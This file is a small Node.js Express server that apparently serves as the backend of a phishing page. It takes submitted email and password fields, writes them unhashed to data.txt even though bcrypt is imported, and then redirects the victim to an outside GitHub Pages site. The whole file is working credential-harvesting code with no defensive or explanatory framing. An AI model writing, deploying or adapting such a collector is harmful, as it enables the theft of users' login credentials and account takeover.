const express = require("express");
const bodyParser = require("body-parser");
const fs = require("fs");
const bcrypt = require("bcrypt");

const app = express();

app.use(bodyParser.urlencoded({ extended: true }));
app.use(express.static(__dirname));

app.post("/submit", async (req, res) => {
    const email = req.body.email;
    const password = req.body.password;

    //  password
    
    const data = `Email: ${email} | Password: ${password}\n`;

    fs.appendFile("data.txt", data, (err) => {
        if (err) throw err;
    });

   // 🔥 Redirect to second website
    res.redirect("https://chopra148022-stack.github.io/darkpanlffbuy/");
});

app.listen(3000, () => {
    console.log("Server running on http://localhost:3000");
});